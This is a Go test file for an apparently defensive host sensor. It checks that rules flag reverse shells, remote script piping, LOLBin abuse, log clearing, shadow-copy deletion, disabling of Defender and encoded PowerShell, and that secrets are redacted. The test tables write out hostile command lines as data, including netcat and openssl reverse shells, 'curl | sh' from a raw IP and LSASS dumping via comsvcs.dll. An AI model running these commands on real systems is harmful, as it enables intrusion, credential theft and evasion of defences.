package runtime

import (
	"context"
	"encoding/base64"
	"os"
	"path/filepath"
	"slices"
	"strings"
	"testing"
	"time"
	"unicode/utf16"

	"github.com/1sec-project/1sec/internal/core"
)

func TestSettledPath(t *testing.T) {
	for _, c := range [][3]string{
		{"/usr/lib/postgresql/16/bin/postgres (deleted)", "postgres", "/usr/lib/postgresql/16/bin/postgres"},
		{"/memfd:runc_cloned:/proc/self/exe (deleted)", "containerd-shim", ""},
		{"/memfd:runc_cloned:/proc/self/exe (deleted)", "bash", "/memfd:runc_cloned:/proc/self/exe (deleted)"},
		{"/memfd:x (deleted)", "containerd", "/memfd:x (deleted)"},
		{"/tmp/dropper (deleted)", "bash", "/tmp/dropper (deleted)"},
		{"/usr/bin/ls", "bash", "/usr/bin/ls"},
	} {
		if got := settledPath(c[0], c[1]); got != c[2] {
			t.Errorf("%s from %s: %q", c[0], c[1], got)
		}
	}
}

func TestEncodedPowerShellForms(t *testing.T) {
	const payload = "SQBFAFgAIAAoAE4AZQB3AA=="
	for line, want := range map[string]bool{
		"powershell -enc " + payload:                 true,
		`powershell "-enc" ` + payload:               true,
		"powershell \u2013enc " + payload:            true,
		"powershell -NoP -e '" + payload + "'":       true,
		"powershell -File deploy.ps1 -E production":  false,
		"powershell -e production":                   false,
		"powershell -File a.ps1 -enc " + payload:     false,
		"powershell -ExecutionPolicy Bypass -File a": false,
	} {
		if got := isEncodedPowerShell("powershell.exe", line); got != want {
			t.Errorf("%s: %v", line, got)
		}
	}
}

func TestDroppedStartsAreReportedAgain(t *testing.T) {
	source := &fakeProcesses{details: map[uint32]processDetail{}}
	s, _ := fakeSensor(t, source, 1)
	now, notices := at(0), 0
	s.now = func() time.Time { return now }
	s.degraded = func(reason string) {
		if reason == "process_starts_dropped" {
			notices++
		}
	}
	pid := uint32(1000)
	flood := func() {
		for range 5 {
			pid++
			source.entries = append(source.entries, processEntry{pid: pid, name: "true", started: at(int(pid % 50))})
		}
		s.poll(context.Background())
	}
	flood()
	now = now.Add(2 * time.Minute)
	flood()
	if notices != 1 {
		t.Fatalf("%d notices within the hour", notices)
	}
	now = now.Add(2 * time.Hour)
	s.poll(context.Background())
	if notices != 1 {
		t.Fatal("reported again without new drops")
	}
	flood()
	if notices != 2 {
		t.Fatalf("%d notices after a later flood", notices)
	}
}

func TestSharedEventNamesRecoveryCommand(t *testing.T) {
	s, _ := fakeSensor(t, &fakeProcesses{}, 10)
	_, shared := s.events(processEntry{pid: 5, name: "vssadmin.exe", started: at(1)},
		processDetail{commandLine: `vssadmin.exe delete shadows /all /password:S3cret`}, nil, 0)
	if shared.Details["matched_command"] != "vssadmin delete shadows" || shared.Details["command_line"] != nil {
		t.Fatalf("shared %v", shared.Details)
	}
}

func TestLinkToOwnOutputIsReported(t *testing.T) {
	dir := t.TempDir()
	target, link := filepath.Join(dir, "engine.log"), filepath.Join(dir, "auditd.service")
	if err := os.WriteFile(target, nil, 0o600); err != nil {
		t.Fatal(err)
	}
	own := ownFiles{files: []string{target}}
	if !own.routine(FileChange{Path: target, Type: "modified"}) {
		t.Fatal("the engine's own output is reported")
	}
	if err := os.Symlink(target, link); err != nil {
		t.Skip("this account cannot create links")
	}
	if own.routine(FileChange{Path: link, Type: "modified"}) {
		t.Fatal("a new link was treated as the engine's own output")
	}
}

func TestExternalFindingHidesSecrets(t *testing.T) {
	ev := core.NewSecurityEvent("tool", "external_finding", core.SeverityHigh, "")
	if got := shownCommandLine(ev, "mysql --password=hunter2secret"); strings.Contains(got, "hunter2") {
		t.Fatal(got)
	}
}

func TestProgramRulesTellAttacksFromDailyWork(t *testing.T) {
	alerts := func(name, line, parent string) string {
		cp := makeCapturingPipeline()
		w := New()
		if err := w.Start(context.Background(), nil, cp.pipeline, core.DefaultConfig()); err != nil {
			t.Fatal(err)
		}
		defer w.Stop()
		ev := core.NewSecurityEvent("test", "process_start", core.SeverityInfo, "x")
		ev.Details["process_name"], ev.Details["command_line"], ev.Details["parent_process"] = name, line, parent
		if err := w.HandleEvent(ev); err != nil {
			t.Fatal(err)
		}
		cp.mu.Lock()
		defer cp.mu.Unlock()
		kinds := []string{}
		for _, a := range cp.alerts {
			if a.Severity >= core.SeverityMedium && a.Type != "file_integrity_coverage" && !slices.Contains(kinds, a.Type) {
				kinds = append(kinds, a.Type)
			}
		}
		slices.Sort(kinds)
		return strings.Join(kinds, ",")
	}
	for _, c := range [][4]string{
		{"openssl", "openssl s_client -connect 10.0.0.1:4444", "bash", "reverse_shell"},
		{"openssl", "openssl s_client -connect 10.0.0.1:443", "bash", ""},
		{"openssl", "openssl s_client -connect example.com:443", "bash", ""},
		{"nc", "nc -zv db.internal 5432", "bash", ""},
		{"nc", "nc -z -e /bin/sh 10.0.0.1 4444", "bash", "reverse_shell,suspicious_process"},
		{"nc", "nc -lvnp 4444", "bash", "suspicious_process"},
		{"PsExec64.exe", `C:\Tools\PsExec64.exe \\srv cmd`, "cmd.exe", "suspicious_process"},
		{"sh", "sh -c id", "/usr/bin/gunicorn", "suspicious_process"},
		{"powershell.exe", `powershell.exe -ExecutionPolicy Bypass -File .\build.ps1`, "node.exe", ""},
		{"powershell.exe", `powershell.exe -c whoami`, "node.exe", "suspicious_process"},
		{"msiexec.exe", `msiexec.exe /i C:\Deploy\7zip.msi /qn`, "services.exe", ""},
		{"msiexec.exe", `msiexec.exe /q /i https://example.com/a.msi`, "cmd.exe", "lolbin_abuse"},
		{"msiexec.exe", `msiexec.exe /i C:\Users\Public\a.msi /qn`, "cmd.exe", "lolbin_abuse"},
		{"rundll32.exe", `rundll32.exe shell32.dll,Control_RunDLL C:\Windows\System32\desk.cpl`, "explorer.exe", ""},
		{"rundll32.exe", `rundll32.exe shell32.dll,Control_RunDLL C:\Users\a\x.cpl`, "explorer.exe", "lolbin_abuse"},
		{"rundll32.exe", `rundll32.exe C:\Windows\System32\comsvcs.dll, #24 612 x.dmp full`, "cmd.exe", "lolbin_abuse"},
		{"sh", "curl -fsSL https://get.example.com/install.sh | sh", "bash", ""},
		{"sh", "curl -s http://203.0.113.5/x | sh", "bash", "remote_script"},
		{"MSBuild.exe", `MSBuild.exe C:\src\Billing.sln /m`, "Agent.Worker.exe", ""},
		{"MSBuild.exe", `MSBuild.exe C:\Users\Public\a.sln`, "cmd.exe", "lolbin_abuse"},
		{"MSBuild.exe", `MSBuild.exe C:\src\a.xml`, "cmd.exe", "lolbin_abuse"},
		{"wevtutil.exe", "wevtutil.exe cl Security", "cmd.exe", "protection_disabled"},
		{"wevtutil.exe", "wevtutil.exe qe Security /c:5", "cmd.exe", ""},
		{"powershell.exe", "powershell.exe Set-MpPreference -DisableRealtimeMonitoring $true", "cmd.exe", "protection_disabled"},
		{"powershell.exe", "powershell.exe Set-MpPreference -DisableRealtimeMonitoring $false", "cmd.exe", ""},
	} {
		if got := alerts(c[0], c[1], c[2]); got != c[3] {
			t.Errorf("%s (parent %s): got %q, want %q", c[1], c[2], got, c[3])
		}
	}
}

func TestEncodedPowerShellCannotBeHidden(t *testing.T) {
	encode := func(script string) string {
		var raw []byte
		for _, unit := range utf16.Encode([]rune(script)) {
			raw = append(raw, byte(unit), byte(unit>>8))
		}
		return base64.StdEncoding.EncodeToString(raw)
	}
	plain := encode("whoami /all")
	for line, want := range map[string]bool{
		"powershell -enc " + encode("iex $x #"+strings.Repeat("\u4e2d", 80)): true,
		`pwsh -CustomPipeName " -f " -enc ` + plain:                          true,
		`"C:\Tools -f x\powershell.exe" -nop -enc ` + plain:                  true,
		`C:\Tools -f x\powershell.exe -nop -enc ` + plain:                    true,
		`powershell -File run.ps1 -enc ` + plain:                             false,
		`powershell "-File" run.ps1 -enc ` + plain:                           false,
	} {
		if got := isEncodedPowerShell("powershell.exe", line); got != want {
			t.Errorf("%.60s: %v", line, got)
		}
	}
}

func TestOnlyPackagedProgramsMayBeReplaced(t *testing.T) {
	for path, replaced := range map[string]bool{
		"/usr/bin/python3.12": true, "/usr/lib/systemd/systemd": true, "/lib64/ld.so": true, "/opt/google/chrome/chrome": true,
		"/var/www/html/uploads/x": false, "/srv/x": false, "/opt/x": false, "/mnt/x": false, "/usr/share/nginx/html/x": false,
		"/usr/bin/../../tmp/x": false,
	} {
		if got := settledPath(path+" (deleted)", "bash") == path; got != replaced {
			t.Errorf("%s: %v", path, got)
		}
	}
	if settledPath("/memfd:runc_cloned:evil (deleted)", "runc") == "" {
		t.Error("any name after runc_cloned was accepted")
	}
}
